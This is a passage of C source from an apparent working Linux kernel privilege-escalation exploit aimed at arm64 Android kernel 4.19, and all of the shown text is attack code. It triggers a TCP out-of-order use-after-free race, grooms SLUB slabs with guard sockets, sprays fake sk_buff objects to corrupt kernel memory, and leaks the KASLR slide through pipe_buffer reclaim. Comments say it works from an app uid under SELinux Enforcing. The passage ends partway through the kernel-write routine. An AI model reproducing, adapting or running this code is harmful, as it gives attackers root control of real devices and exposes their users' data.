    int cand_basic = (ql.v_done && ql.peer_inflight_sampled && ql.peer_inflight_at_v && out->oob_before);
    out->connected = (vl.final_error == 0 && ql.final_error == 0);
    out->pre_gate = (cand_basic && out->connected && ql.l_before_v);
    if (ql.v_send_ns && old.t_armed_ns)
        out->v_off_us = (long long)((ql.v_send_ns - old.t_armed_ns) / 1000ULL);

    if (out->pre_gate) {
        set_opt(victim_fd, IPPROTO_IPV6, IPV6_MINHOPCOUNT, 200);
        dl = now_ns() + 3000000000ULL;
        while (!atomic_load(&old.done) && now_ns() < dl) asm volatile("" ::: "memory");
        int odok = atomic_load(&old.done) ? 1 : 0;
        pthread_join(t_old, NULL);
        ml = sizeof(mem); memset(mem, 0, sizeof(mem));
        getsockopt(victim_fd, SOL_SOCKET, SO_MEMINFO, mem, &ml);
        out->rma = mem[0]; out->bla = mem[7];
        if (old.t_done_ns > old.t_armed_ns)
            out->od_off_us = (long long)((old.t_done_ns - old.t_armed_ns) / 1000ULL);
        out->root_gate = (odok && out->rma == 0 && out->bla == 0);
    } else {
        atomic_store(&old.cancel, 1);
        dl = now_ns() + 1000000000ULL;
        while (!atomic_load(&old.done) && now_ns() < dl) { asm volatile("" ::: "memory"); }
        pthread_join(t_old, NULL);
        if (old.t_done_ns > old.t_armed_ns)
            out->od_off_us = (long long)((old.t_done_ns - old.t_armed_ns) / 1000ULL);
    }
    return 0;
}

struct gpair { int tx, rx; };
static struct gpair g_guards[FULL_GUARD_COUNT];
static int g_guard_listener = -1;

static int guard_establish_all(unsigned want, int *made_out) {
    struct sockaddr_in local = { .sin_family = AF_INET, .sin_addr.s_addr = htonl(INADDR_LOOPBACK) };
    socklen_t al = sizeof(local);
    int l = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (l < 0) return -1;
    set_opt(l, SOL_SOCKET, SO_REUSEADDR, 1);
    if (bind(l, (struct sockaddr *)&local, sizeof(local)) || listen(l, 128) ||
        getsockname(l, (struct sockaddr *)&local, &al)) { close(l); return -1; }
    g_guard_listener = l;
    unsigned made = 0;
    for (unsigned i = 0; i < want; i++) {
        int tx = socket(AF_INET, SOCK_STREAM | SOCK_CLOEXEC, 0);
        if (tx < 0) break;
        set_opt(tx, IPPROTO_TCP, TCP_NODELAY, 1);
        if (connect(tx, (struct sockaddr *)&local, sizeof(local))) { close(tx); break; }
        int rx = accept4(l, NULL, NULL, SOCK_CLOEXEC);
        if (rx < 0) { close(tx); break; }
        set_opt(rx, IPPROTO_TCP, TCP_NODELAY, 1);
        g_guards[i].tx = tx; g_guards[i].rx = rx;
        made++;
    }
    *made_out = (int)made;
    return made >= (int)want ? 0 : -1;
}

static int arm_guards_range(unsigned first, unsigned end) {
    unsigned n = end - first;
    for (unsigned i = first; i < end; i++) {
        char b = (char)i;
        if (send(g_guards[i].tx, &b, 1, MSG_NOSIGNAL) != 1) return -1;
    }
    uint64_t dl = deadline_ms(3000);
    unsigned done_cnt = 0;
    unsigned char *fin = calloc(n, 1);
    while (done_cnt < n) {
        for (unsigned i = first; i < end; i++) {
            if (fin[i - first]) continue;
            int q = 0;
            ioctl(g_guards[i].rx, FIONREAD, &q);
            if (q == 1) { fin[i - first] = 1; done_cnt++; }
        }
        if (done_cnt == n) break;
        if (now_ns() > dl) { free(fin); return -1; }
        sched_yield();
    }
    free(fin);
    return 0;
}

static int drain_one_guard(unsigned i) {
    char b;
    for (int t = 0; t < 2000; t++) {
        ssize_t r = recv(g_guards[i].rx, &b, 1, MSG_DONTWAIT);
        if (r == 1) return 0;
        if (r == 0) return -1;
        if (errno != EAGAIN && errno != EINTR) return -1;
        sched_yield();
    }
    return -1;
}

static int drain_guards_range(unsigned first, unsigned end, int reverse) {
    if (!reverse) {
        for (unsigned i = first; i < end; i++) if (drain_one_guard(i)) return -1;
    } else {
        for (unsigned i = end; i > first; i--) if (drain_one_guard(i - 1)) return -1;
    }
    return 0;
}

static void reclaim_reserved_guards(const int rc[4]) {
    /* Drain each reservation on the CPU that allocated it (muling0721 4.19
     * stage).  Remote frees would park the target slab on another CPU's
     * partial list; draining in place lets SLUB push the target slab to
     * node->partial and free it to buddy. */
    for (unsigned i = 0; i < FULL_RECLAIM_CPU_COUNT; i++) {
        unsigned first_guard = FULL_PRE_GUARD_COUNT - (i + 1U) * FULL_RECLAIM_GUARDS_PER_CPU;
        unsigned end_guard = first_guard + FULL_RECLAIM_GUARDS_PER_CPU;
        pin_cpu(rc[i]);
        drain_guards_range(first_guard, end_guard, 1);
    }
}

/* Empty the order-2 skbuff_fclone_cache slab holding the stale skb2 and
 * force SLUB to return it to buddy.  14 full guard slabs push the frozen
 * per-CPU partial list (cpu_partial=13 for size-512) to node->partial, then
 * the target slab's <=32 post guards are drained in reverse so the page is
 * freed at the very last recv, just before the fake kmalloc-512 spray.  All
 * later post guards stay allocated so no other order-2 page gets in front of
 * the target page on the buddy freelist. */
static int release_target_fclone_slab(void) {
    for (unsigned i = 0; i < 14U; i++) {
        unsigned index = FULL_PRE_GUARD_COUNT + 96U + 32U * i;
        if (index >= FULL_GUARD_COUNT) break;
        if (drain_one_guard(index)) return -1;
    }
    for (unsigned i = 32U; i > 0U; i--) {
        if (drain_one_guard(FULL_PRE_GUARD_COUNT + i - 1U)) return -1;
    }
    return 0;
}

static void cleanup_guards_abortive(int pairs_made) {
    struct linger ab = { 1, 0 };
    for (int i = 0; i < pairs_made; i++) {
        if (g_guards[i].tx >= 0) setsockopt(g_guards[i].tx, SOL_SOCKET, SO_LINGER, &ab, sizeof(ab));
        if (g_guards[i].rx >= 0) setsockopt(g_guards[i].rx, SOL_SOCKET, SO_LINGER, &ab, sizeof(ab));
    }
    for (int i = 0; i < pairs_made; i++) {
        if (g_guards[i].tx >= 0) { close(g_guards[i].tx); g_guards[i].tx = -1; }
        if (g_guards[i].rx >= 0) { close(g_guards[i].rx); g_guards[i].rx = -1; }
    }
    if (g_guard_listener >= 0) { close(g_guard_listener); g_guard_listener = -1; }
}

static int g_sv[MAX_SPRAY_PAIRS][2];
static unsigned char g_payload[DG_LEN];

static void prep_spray_sockets(void) {
    int made = 0;
    struct timeval tv = { .tv_sec = 0, .tv_usec = 300000 };
    for (int i = 0; i < MAX_SPRAY_PAIRS; i++) {
        int sv[2];
        if (socketpair(AF_UNIX, SOCK_STREAM | SOCK_CLOEXEC, 0, sv)) break;
        set_opt(sv[0], SOL_SOCKET, SO_SNDBUF, 4 << 20);
        setsockopt(sv[0], SOL_SOCKET, SO_SNDTIMEO, &tv, sizeof(tv));
        g_sv[i][0] = sv[0]; g_sv[i][1] = sv[1];
        made++;
    }
    logmsg("[*] AF_UNIX STREAM spray sockets prepared: %d", made);
}

static void drain_spray_sockets(void) {
    static unsigned char rbuf[65536];
    for (int i = 0; i < MAX_SPRAY_PAIRS; i++) {
        if (g_sv[i][1] <= 0) continue;
        for (;;) {
            ssize_t r = recv(g_sv[i][1], rbuf, sizeof(rbuf), MSG_DONTWAIT);
            if (r <= 0) break;
        }
    }
}

static void set_fake(uint64_t T, uint32_t amount) {
    memset(g_payload, 0, SPRAY_LEN);
    uint64_t destr = g_ktext + OFF_SOCK_RMEM_FREE;
    uint64_t sk = T - SOCK_RMEM_ALLOC_OFF;
    unsigned char pagebuf[FRAG_PAGE_SZ];
    memset(pagebuf, 0, sizeof(pagebuf));
    #define EMIT(ptr) do { \
        unsigned char *_f = (unsigned char *)(ptr); \
        *(uint64_t *)(_f + SKB_RB_PARENT_COLOR) = 3ULL; \
        *(uint64_t *)(_f + 0x08) = 0ULL; \
        *(uint64_t *)(_f + 0x10) = 0ULL; \
        *(uint64_t *)(_f + SKB_SK) = sk; \
        *(uint64_t *)(_f + SKB_REFDST) = 0ULL; \
        *(uint64_t *)(_f + SKB_DESTRUCTOR) = destr; \
        *(uint64_t *)(_f + SKB_SP) = 0ULL; \
        *(uint64_t *)(_f + SKB_NFCT) = 0ULL; \
        _f[SKB_FCLONE_BYTE] = (2U << 2); \
        *(uint64_t *)(_f + SKB_HEAD) = 0ULL; \
        *(uint32_t *)(_f + SKB_TRUESIZE) = amount; \
        *(uint32_t *)(_f + SKB_USERS) = 1U; \
        *(uint32_t *)(_f + SKB_FCLONE_REF) = 2U; \
    } while (0)
    for (unsigned long k = 0; k < 32; k++) {
        unsigned long off = k * SLOT_STRIDE + SLOT_FAKE_OFF;
        EMIT(pagebuf + off);
    }
    memcpy(g_payload + SPRAY_HDR, pagebuf, FRAG_PAGE_SZ);
    #undef EMIT
}

static int spray_pages(void) {
    int sent = 0;
    for (int i = 0; i < MAX_SPRAY_PAIRS; i++) {
        if (g_sv[i][0] <= 0) continue;
        for (int k = 0; k < DG_PER_PAIR; k++) {
            ssize_t r = send(g_sv[i][0], g_payload, SPRAY_LEN, MSG_NOSIGNAL);
            if (r != (ssize_t)SPRAY_LEN) {
                logmsg("[!] spray partial/fail i=%d k=%d r=%zd errno=%d", i, k, r, errno);
                break;
            }
            sent++;
        }
    }
    return sent;
}

/* ============ kmalloc-512 fake-skb option spray (4.19 arm64) ============
 * Ported from the verified muling0721 4.19 stage.  Each AF_INET6 UDP socket
 * gets a 504-byte ipv6_txoptions object via IPV6_2292PKTOPTIONS (option 6)
 * from a 440-byte cmsg buffer; that buffer is copied to object offset 64, so
 * the fake sk_buff sits at object offset 248 (message offset 184) ==
 * sk_buff_fclones.skb2.  kmalloc-512 has the same order-2 slab geometry as
 * skbuff_fclone_cache on CPH2333 (32 objects, 4 pages), so a freshly
 * allocated kmalloc-512 slab takes the just-released fclone page and lands
 * the fake sk_buff exactly on the stale skb2 pointer.  Destructor
 * sock_rmem_free(T - 0x108) then subtracts `amount` from *(u32 *)T. */
#define OPT_SPRAY_MAX 15500
#define OPT_MSG_LEN   440
#define OPT_FAKE_OFF  184
#define OPT_IPV6_2292PKTOPTIONS 6
#define FILLER_MAX_RX 48
#define FILLER_MAX_PACKETS 768
#define FILLER_PACKET_SIZE 80
#define FILLER_SKB_TRUESIZE 768U

static int g_opt_fd[OPT_SPRAY_MAX];
static int g_opt_made = 0;
static unsigned char g_opt_msg[OPT_MSG_LEN];
static int g_filler_rx[FILLER_MAX_RX];
static int g_filler_rx_made = 0;
static int g_filler_tx = -1;
static unsigned int g_filler_queued = 0;

static void opt_put_u32(unsigned char *d, size_t off, uint32_t v) {
    if (off + 4 <= OPT_MSG_LEN) memcpy(d + off, &v, 4);
}
static void opt_put_u64(unsigned char *d, size_t off, uint64_t v) {
    if (off + 8 <= OPT_MSG_LEN) memcpy(d + off, &v, 8);
}
static void build_opt_msg(uint64_t T, uint32_t amount) {
    const size_t fake = OPT_FAKE_OFF;
    uint64_t sk = T - SOCK_RMEM_ALLOC_OFF;
    uint64_t destr = g_ktext + OFF_SOCK_RMEM_FREE;
    memset(g_opt_msg, 0, OPT_MSG_LEN);
    /* cmsghdr + one obsolete type-2 IPv6 routing header */
    opt_put_u64(g_opt_msg, 0, (uint64_t)OPT_MSG_LEN);
    opt_put_u32(g_opt_msg, 8, 41 /* IPPROTO_IPV6 */);
    opt_put_u32(g_opt_msg, 12, 5 /* IPV6_2292RTHDR */);
    g_opt_msg[16] = 0; g_opt_msg[17] = 2; g_opt_msg[18] = 2; g_opt_msg[19] = 1;
    /* fake sk_buff: rbnode={3,0,0}, sk, destructor, truesize, fclone/refs */
    opt_put_u64(g_opt_msg, fake + 0, 3ULL);
    opt_put_u64(g_opt_msg, fake + 24, sk);
    opt_put_u64(g_opt_msg, fake + 96, destr);
    opt_put_u32(g_opt_msg, fake + 240, amount);
    g_opt_msg[fake + 142] = 8U;
    opt_put_u32(g_opt_msg, fake + 244, 1U);
    opt_put_u32(g_opt_msg, fake + 248, 2U);
}
static int count_open_fds(void) {
    DIR *d = opendir("/proc/self/fd");
    if (!d) return 0;
    int n = 0;
    struct dirent *de;
    while ((de = readdir(d)) != NULL) {
        if (de->d_name[0] == '.') continue;
        n++;
    }
    closedir(d);
    return n;
}
static void opt_spray_prepare(void) {
    if (g_opt_made > 0) return;
    int open = count_open_fds();
    int want = 31000 - open - 4000; /* leave room for the next stages' guards */
    if (want > OPT_SPRAY_MAX) want = OPT_SPRAY_MAX;
    if (want < 2000) want = 2000;
    for (int i = 0; i < want; i++) {
        int fd = socket(AF_INET6, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (fd < 0) break;
        g_opt_fd[i] = fd;
        g_opt_made++;
    }
    logmsg("[opt] prepared %d AF_INET6 option-spray sockets (open_fds=%d)", g_opt_made, open);
}
static void opt_spray_cleanup(void) {
    for (int i = 0; i < g_opt_made; i++) {
        if (g_opt_fd[i] >= 0) close(g_opt_fd[i]);
        g_opt_fd[i] = -1;
    }
    g_opt_made = 0;
    for (int i = 0; i < g_filler_rx_made; i++) {
        if (g_filler_rx[i] >= 0) close(g_filler_rx[i]);
        g_filler_rx[i] = -1;
    }
    g_filler_rx_made = 0;
    if (g_filler_tx >= 0) { close(g_filler_tx); g_filler_tx = -1; }
    g_filler_queued = 0;
}
static int prefill_kmalloc512(void) {
    unsigned char payload[FILLER_PACKET_SIZE];
    memset(payload, 'F', sizeof(payload));
    if (g_filler_tx < 0) g_filler_tx = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
    if (g_filler_tx < 0) return -1;
    for (int i = 0; i < FILLER_MAX_RX; i++) {
        int rx = socket(AF_INET, SOCK_DGRAM | SOCK_CLOEXEC, 0);
        if (rx < 0) break;
        g_filler_rx[g_filler_rx_made++] = rx;
        int large = 1 << 20;
        setsockopt(rx, SOL_SOCKET, SO_RCVBUF, &large, sizeof(large));
        int actual = 0; socklen_t ol = sizeof(actual);
        if (getsockopt(rx, SOL_SOCKET, SO_RCVBUF, &actual, &ol) != 0 || actual <= 0) actual = 212992;
        struct sockaddr_in a;
        memset(&a, 0, sizeof(a));
        a.sin_family = AF_INET;
        a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
        a.sin_port = 0;
        if (bind(rx, (struct sockaddr *)&a, sizeof(a)) != 0) break;
        socklen_t al = sizeof(a);
        if (getsockname(rx, (struct sockaddr *)&a, &al) != 0) break;
        unsigned queued = (unsigned)actual / FILLER_SKB_TRUESIZE;
        if (queued > FILLER_MAX_PACKETS) queued = FILLER_MAX_PACKETS;
        unsigned packets = queued + 24U;
        while (packets-- != 0U) {
            ssize_t s = sendto(g_filler_tx, payload, sizeof(payload), MSG_DONTWAIT | MSG_NOSIGNAL,
                               (struct sockaddr *)&a, sizeof(a));
            if (s < 0 && (errno == EINTR || errno == EAGAIN || errno == ENOBUFS)) continue;
            if (s != (ssize_t)sizeof(payload)) break;
        }
        g_filler_queued += queued;
    }
    logmsg("[opt] prefill kmalloc-512 filler_queued=%u rx=%d", g_filler_queued, g_filler_rx_made);
    return g_filler_queued > 0 ? 0 : -1;
}
static int spray_opt_batch(unsigned first, unsigned count) {
    for (unsigned i = 0; i < count; i++) {
        if (setsockopt(g_opt_fd[first + i], IPPROTO_IPV6, OPT_IPV6_2292PKTOPTIONS,
                       g_opt_msg, sizeof(g_opt_msg)) != 0)
            return errno;
    }
    return 0;
}
static int spray_opt_all(const int rc[4]) {
    unsigned per = (unsigned)g_opt_made / 4U;
    int sent = 0;
    for (int i = 0; i < 4; i++) {
        unsigned first = (unsigned)i * per;
        unsigned count = (i == 3) ? (unsigned)g_opt_made - first : per;
        if (!count) continue;
        pin_cpu(rc[i]);
        int er = spray_opt_batch(first, count);
        if (er) { logmsg("[opt] spray fail batch=%d errno=%d", i, er); break; }
        sent += (int)count;
    }
    return sent;
}


/* ================= KASLR leak without perf_event_open ====================
 * Ported from V4bel/UAR phase 3+4 (and the muling0721 4.19 port):
 *  1. the same TCP OOO UAF race leaves a stale rb-node on the victim,
 *  2. Q's abortive close drops the remaining fclone ref, an auxiliary
 *     connection's "B" packet reuses the freed fclone slot,
 *  3. connect(AF_UNSPEC) on the victim purges the stale node again, freeing
 *     the auxiliary B packet and its kmalloc-2k data buffer,
 *  4. 384 pipe rings resized to 128 KiB reclaim that buffer (32 * 40 byte
 *     pipe_buffer entries = 1280 bytes); B starts at offset 80, so MSG_PEEK
 *     on the auxiliary socket reads pipe_buffer[2].ops == anon_pipe_buf_ops.
 * Works from the app uid under SELinux Enforcing (no perf_event_open).
 */
#define OFF_ANON_PIPE_BUF_OPS 0x01768a80ULL  /* 0xffffff80097e8a80 - _text */
#define KASLR_ALIGN           0x200000ULL
#define KASLR_MAX             0x3000000000ULL
#define LEAK_PIPE_COUNT       384
#define LEAK_PIPE_SIZE        131072
#define LEAK_PIPE_RETIRE_SIZE 16384
#define LEAK_PIPE_FILL        8193
#define LEAK_LOST_SIZE        80
#define LEAK_B_SIZE           64

struct leak_aux_arg {
    atomic_int ready, phase, b_done, release, error;
    int tx, rx, cpu;
};

static int send_dontwait_once(int fd, const void *buf, size_t len) {
    ssize_t s;
    do { s = send(fd, buf, len, MSG_DONTWAIT | MSG_NOSIGNAL); } while (s < 0 && errno == EINTR);
    if (s == (ssize_t)len) return 0;
    return s < 0 ? errno : EIO;
}

static void *leak_aux_thread(void *o) {
    struct leak_aux_arg *a = (struct leak_aux_arg *)o;
    pin_cpu(a->cpu);
    unsigned char lost[LEAK_LOST_SIZE], behind[LEAK_B_SIZE], byte;
    memset(lost, 'L', sizeof(lost));
    memset(behind, 'B', sizeof(behind));
    int se = send_dontwait_once(a->tx, lost, sizeof(lost));
    if (se) atomic_store(&a->error, se);
    atomic_store(&a->ready, 1);
    if (se) { atomic_store(&a->b_done, 1); return NULL; }
    while (!atomic_load(&a->phase)) usleep(100);
    if (atomic_load(&a->phase) < 0) { atomic_store(&a->b_done, 1); return NULL; }
    int be = send_dontwait_once(a->tx, behind, sizeof(behind));
    if (be == 0) (void)recv(a->rx, &byte, 1, MSG_PEEK | MSG_DONTWAIT);
    else atomic_store(&a->error, be);
    atomic_store(&a->b_done, 1);
    while (!atomic_load(&a->release)) usleep(100);
    return NULL;
}

static int make_leak_aux_pair(const struct sock_filter *prog, int nins, int *tx_out, int *rx_out) {
    /* Match the verified 4.19 UAR reference: IPv4 loopback listener with the
     * classic BPF filter attached to the accepted socket. */
    struct sockaddr_in a;
    memset(&a, 0, sizeof(a));
    a.sin_family = AF_INET;
    a.sin_addr.s_addr = htonl(INADDR_LOOPBACK);
    a.sin_port = 0;
    socklen_t al = sizeof(a);
    int l = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (l < 0) return -1;
    set_opt(l, SOL_SOCKET, SO_REUSEADDR, 1);
    set_opt(l, IPPROTO_TCP, TCP_NODELAY, 1);
    if (bind(l, (struct sockaddr *)&a, sizeof(a)) || listen(l, 64) ||
        getsockname(l, (struct sockaddr *)&a, &al)) { close(l); return -1; }
    int tx = socket(AF_INET, SOCK_STREAM | SOCK_NONBLOCK | SOCK_CLOEXEC, 0);
    if (tx < 0) { close(l); return -1; }
    set_opt(tx, IPPROTO_TCP, TCP_NODELAY, 1);
    if (connect_until(tx, (struct sockaddr *)&a, sizeof(a), deadline_ms(1000))) {
        close(tx); close(l); return -1;
    }
    int rx = -1;
    uint64_t dl = deadline_ms(1000);
    for (;;) {
        rx = accept4(l, NULL, NULL, SOCK_CLOEXEC | SOCK_NONBLOCK);
        if (rx >= 0) break;
        if (now_ns() >= dl || (errno != EAGAIN && errno != EWOULDBLOCK && errno != EINTR)) break;
        usleep(200);
    }
    close(l);
    if (rx < 0) { close(tx); return -1; }
    set_opt(rx, IPPROTO_TCP, TCP_NODELAY, 1);
    struct sock_fprog fp = { .len = (unsigned short)nins, .filter = (struct sock_filter *)prog };
    if (setsockopt(rx, SOL_SOCKET, SO_ATTACH_FILTER, &fp, sizeof(fp))) {
        close(tx); close(rx); return -1;
    }
    *tx_out = tx;
    *rx_out = rx;
    return 0;
}

/* One UAR KASLR leak attempt. Follows the verified 4.19 reference
 * (muling0721/cve-2026-143204-kernel4.19): the read primitive needs no
 * PCLM50 guard pairs, uses an IPv4 loopback aux pair, and after a valid scan
 * retires+closes the 384 pipe rings so they do not pin 48 MiB of pipe pages
 * and kmalloc-2k rings while the subsequent root_gate writes run from this
 * same process. Only genuinely hazardous sockets (aux pair, victim, old)
 * stay open through keep_fd(). */
static int one_leak_attempt(struct sock_filter *prog, const char *tag, uint64_t *slide_out) {
    const int cpu_tuples[8][4] = {
        {0, 1, 2, 3}, {1, 2, 3, 0}, {2, 3, 0, 1}, {3, 0, 1, 2},
        {0, 1, 2, 6}, {1, 2, 3, 6}, {0, 3, 1, 6}, {2, 0, 3, 6},
    };
    const unsigned delays[8] = {80, 100, 120, 140, 60, 160, 90, 110};
    const int nus[4] = {260, 320, 380, 420};
    unsigned long long seq = g_att_seq++;
    int *ct = (int *)cpu_tuples[seq % 8];
    int old_cpu = ct[0], morph_cpu = ct[1], v_cpu = ct[2], q_cpu = ct[3];
    unsigned delay_us = delays[(seq * 5) % 8];
    int n_units = nus[(seq * 3 + seq / 8) % 4];
    int nins = build_filter(prog, n_units);

    if (g_nkeep > 28000) {
        logmsg("[!] kept_fds=%d near limit, parking", g_nkeep);
        park_forever("keep fd limit");
    }

    pin_cpu(q_cpu);

    /* auxiliary pair: L is delayed by the slow filter, B goes OOO */
    int aux_tx = -1, aux_rx = -1;
    if (make_leak_aux_pair(prog, nins, &aux_tx, &aux_rx) != 0) {
        logmsg("[leak] aux pair failed errno=%d", errno);
        return 0;
    }
    struct leak_aux_arg aux;
    memset(&aux, 0, sizeof(aux));
    aux.tx = aux_tx; aux.rx = aux_rx; aux.cpu = q_cpu;
    pthread_t aux_th;
    if (pthread_create(&aux_th, NULL, leak_aux_thread, &aux) != 0) {
        logmsg("[leak] aux thread failed");
        close(aux_tx); close(aux_rx);
        return 0;
    }
    uint64_t dl = deadline_ms(1500);
    while (!atomic_load(&aux.ready) && now_ns() < dl) usleep(50);
    int aux_err = atomic_load(&aux.error);
    int queued = -1;
    ioctl(aux_rx, FIONREAD, &queued);
    if (!atomic_load(&aux.ready) || aux_err || queued != 0) {
        logmsg("[leak] aux L failed ready=%d err=%d queued=%d", atomic_load(&aux.ready), aux_err, queued);
        atomic_store(&aux.phase, -1);
        atomic_store(&aux.release, 1);
        pthread_join(aux_th, NULL);
        close(aux_tx); close(aux_rx);
        return 0;
    }

    unsigned long long pidx = (unsigned long long)g_port_base + seq;
    uint16_t vp = (uint16_t)(2048 + ((2ULL * pidx) % 34000ULL));
    uint16_t qp = vp + 1;
    struct race_res rr;
    int race_rc = run_dual_race(prog, nins, vp, qp, delay_us, 10000ULL, old_cpu, morph_cpu, v_cpu, q_cpu, &rr);

    if (!(race_rc == 0 && rr.root_gate)) {
        atomic_store(&aux.phase, -1);
        atomic_store(&aux.release, 1);
        pthread_join(aux_th, NULL);
        close(aux_tx); close(aux_rx);
        keep_fd(rr.victim_fd); keep_fd(rr.q_fd); keep_fd(rr.old_fd);
        logmsg("[%s] leak miss seq=%llu preG=%d oob=%d rmb=%u rma=%u conn=%d dly=%u nu=%d",
               tag, seq, rr.pre_gate, rr.oob_before, rr.rmb, rr.rma, rr.connected, delay_us, n_units);
        return 0;
    }

    logmsg("[%s] LEAK ROOT GATE PASS seq=%llu dly=%u nu=%d cpus=%d,%d,%d,%d queued=%d",
           tag, seq, delay_us, n_units, old_cpu, morph_cpu, v_cpu, q_cpu, queued);
    g_hazard = 1;
    pin_cpu(q_cpu);
    struct linger ab = { 1, 0 };
    setsockopt(rr.q_fd, SOL_SOCKET, SO_LINGER, &ab, sizeof(ab));
    close(rr.q_fd); rr.q_fd = -1;
    atomic_store(&aux.phase, 1);
    dl = deadline_ms(2000);
    while (!atomic_load(&aux.b_done) && now_ns() < dl) usleep(50);
    int berr = atomic_load(&aux.error);
    logmsg("[%s] q closed; aux B done=%d err=%d", tag, atomic_load(&aux.b_done), berr);
    struct sockaddr unspec = { .sa_family = AF_UNSPEC };
    errno = 0;
    int pr = connect(rr.victim_fd, &unspec, sizeof(unspec));
    int perr = errno;
    logmsg("[%s] natural stale purge connect rc=%d errno=%d", tag, pr, perr);

    int (*pipes)[2] = calloc(LEAK_PIPE_COUNT, sizeof(*pipes));
    int made = 0;
    if (pipes) {
        for (int i = 0; i < LEAK_PIPE_COUNT; i++) {
            if (pipe2(pipes[i], O_CLOEXEC) != 0) break;
            made++;
        }
    }
    int psz0 = (made > 0) ? fcntl(pipes[0][1], F_GETPIPE_SZ) : -1;
    logmsg("[%s] pipes created=%d (default cap=%d) errno=%d", tag, made, psz0, errno);
    atomic_store(&aux.release, 1);
    pthread_join(aux_th, NULL);

    queued = -1;
    ioctl(aux_rx, FIONREAD, &queued);
    int zero = 0;
    int dr = setsockopt(aux_rx, SOL_SOCKET, SO_DETACH_FILTER, &zero, sizeof(zero));
    dl = deadline_ms(2000);
    while (now_ns() < dl) {
        ioctl(aux_rx, FIONREAD, &queued);
        if (queued >= LEAK_LOST_SIZE + LEAK_B_SIZE) break;
        usleep(1000);
    }
    int mr = set_opt(aux_rx, IPPROTO_IP, IP_MINTTL, 200);
    int consumed = 0;
    unsigned char cb[LEAK_LOST_SIZE];
    dl = deadline_ms(1000);
    while (consumed < LEAK_LOST_SIZE && now_ns() < dl) {
        ssize_t r = recv(aux_rx, cb + consumed, LEAK_LOST_SIZE - consumed, MSG_DONTWAIT);
        if (r > 0) { consumed += (int)r; continue; }
        if (r < 0 && (errno == EAGAIN || errno == EWOULDBLOCK || errno == EINTR)) { usleep(200); continue; }
        break;
    }
    unsigned unacked = ~0u;
    for (int i = 0; i < 2000; i++) {
        struct tcp_info ti; socklen_t tl = sizeof(ti);
        memset(&ti, 0, sizeof(ti));
        if (getsockopt(aux_tx, IPPROTO_TCP, TCP_INFO, &ti, &tl) == 0) {
            unacked = ti.tcpi_unacked;
            if (!unacked) break;
        }
        usleep(1000);
    }
    int resized = 0;
    for (int i = 0; i < made; i++) {
        int sz = fcntl(pipes[i][1], F_SETPIPE_SZ, LEAK_PIPE_SIZE);
        if (sz != LEAK_PIPE_SIZE) { logmsg("[%s] F_SETPIPE_SZ i=%d ret=%d errno=%d", tag, i, sz, errno); break; }
        resized++;
    }
    static unsigned char fill[LEAK_PIPE_FILL];
    memset(fill, 'Q', sizeof(fill));
    int filled = 0;
    for (int i = 0; i < made; i++) {
        size_t off = 0;
        while (off < sizeof(fill)) {
            ssize_t w = write(pipes[i][1], fill + off, sizeof(fill) - off);
            if (w > 0) { off += (size_t)w; continue; }
            if (w < 0 && errno == EINTR) continue;
            break;
        }
        if (off == sizeof(fill)) filled++; else break;
    }
    unsigned char data[LEAK_B_SIZE];
    memset(data, 0, sizeof(data));
    ssize_t got = recv(aux_rx, data, sizeof(data), MSG_PEEK | MSG_DONTWAIT);
    uint64_t words[3] = {0, 0, 0};
    memcpy(words, data, sizeof(words));
    uint64_t cand = words[2];
    uint64_t anon_ops = KTEXT_LINK_VA + OFF_ANON_PIPE_BUF_OPS;
    uint64_t slide = cand - anon_ops;
    int ok = (got >= 24 && cand >= anon_ops && slide < KASLR_MAX &&
              (slide & (KASLR_ALIGN - 1)) == 0 && (cand >> 48) == 0xffffULL);
    logmsg("[%s] leak scan got=%zd words=%#llx %#llx %#llx cand=%#llx slide=%#llx ok=%d (detach=%d minttl=%d queued=%d consumed=%d unacked=%u resized=%d filled=%d)",
           tag, got, (unsigned long long)words[0], (unsigned long long)words[1],
           (unsigned long long)words[2], (unsigned long long)cand, (unsigned long long)slide, ok,
           dr, mr, queued, consumed, unacked, resized, filled);

    /* Pipe rings are not hazardous after the candidate has been read: the
     * 4.19 reference retires them to 16 KiB and closes both ends. This frees
     * ~48 MiB and 768 fds before the first root_gate write. */
    int retired = 0, closed_pipes = 0;
    if (pipes) {
        for (int i = 0; i < made; i++) {
            if (fcntl(pipes[i][1], F_SETPIPE_SZ, LEAK_PIPE_RETIRE_SIZE) == LEAK_PIPE_RETIRE_SIZE) retired++;
            if (close(pipes[i][0]) == 0) closed_pipes++;
            if (close(pipes[i][1]) == 0) closed_pipes++;
        }
        free(pipes);
    }
    logmsg("[%s] leak pipes retired=%d/%d closed=%d/%d", tag, retired, made, closed_pipes, made * 2);

    keep_fd(aux_tx); keep_fd(aux_rx);
    keep_fd(rr.victim_fd);
    if (rr.old_fd >= 0) keep_fd(rr.old_fd);
    if (ok) {
        *slide_out = slide;
        logmsg("[%s] LEAK OK slide=%#llx text=%#llx", tag, (unsigned long long)slide,
               (unsigned long long)(KTEXT_LINK_VA + slide));
        return 2;
    }
    logmsg("[%s] LEAK FAIL candidate rejected; retrying", tag);
    return 0;
}

static uint64_t leak_slide_uar(struct sock_filter *prog, int max_attempts) {
    for (int i = 0; i < max_attempts; i++) {
        uint64_t s = 0;
        int r = one_leak_attempt(prog, "kaslr_leak", &s);
        if (r == 2 && s) {
            logmsg("[+] UAR pipe leak slide=%#llx (attempt %d)", (unsigned long long)s, i);
            return s;
        }
    }
    logmsg("[-] UAR pipe leak failed after %d attempts", max_attempts);
    return 0;
}

/* Returns 2 if a root_gate purge write was executed (guards left open!), 0 otherwise. */
static int one_write_attempt(uint64_t T, uint32_t amount, struct sock_filter *prog, const char *tag) {
    const int cpu_tuples[8][4] = {
        {0, 1, 2, 3}, {1, 2, 3, 0}, {2, 3, 0, 1}, {3, 0, 1, 2},
        {0, 1, 2, 6}, {1, 2, 3, 6}, {0, 3, 1, 6}, {2, 0, 3, 6},
    };
    const unsigned delays[8] = {80, 100, 120, 140, 60, 160, 90, 110};
    const int nus[4] = {260, 320, 380, 420};
    unsigned long long seq = g_att_seq++;
    int *ct = (int *)cpu_tuples[seq % 8];
    int old_cpu = ct[0], morph_cpu = ct[1], v_cpu = ct[2], q_cpu = ct[3];
    unsigned delay_us = delays[(seq * 5) % 8];
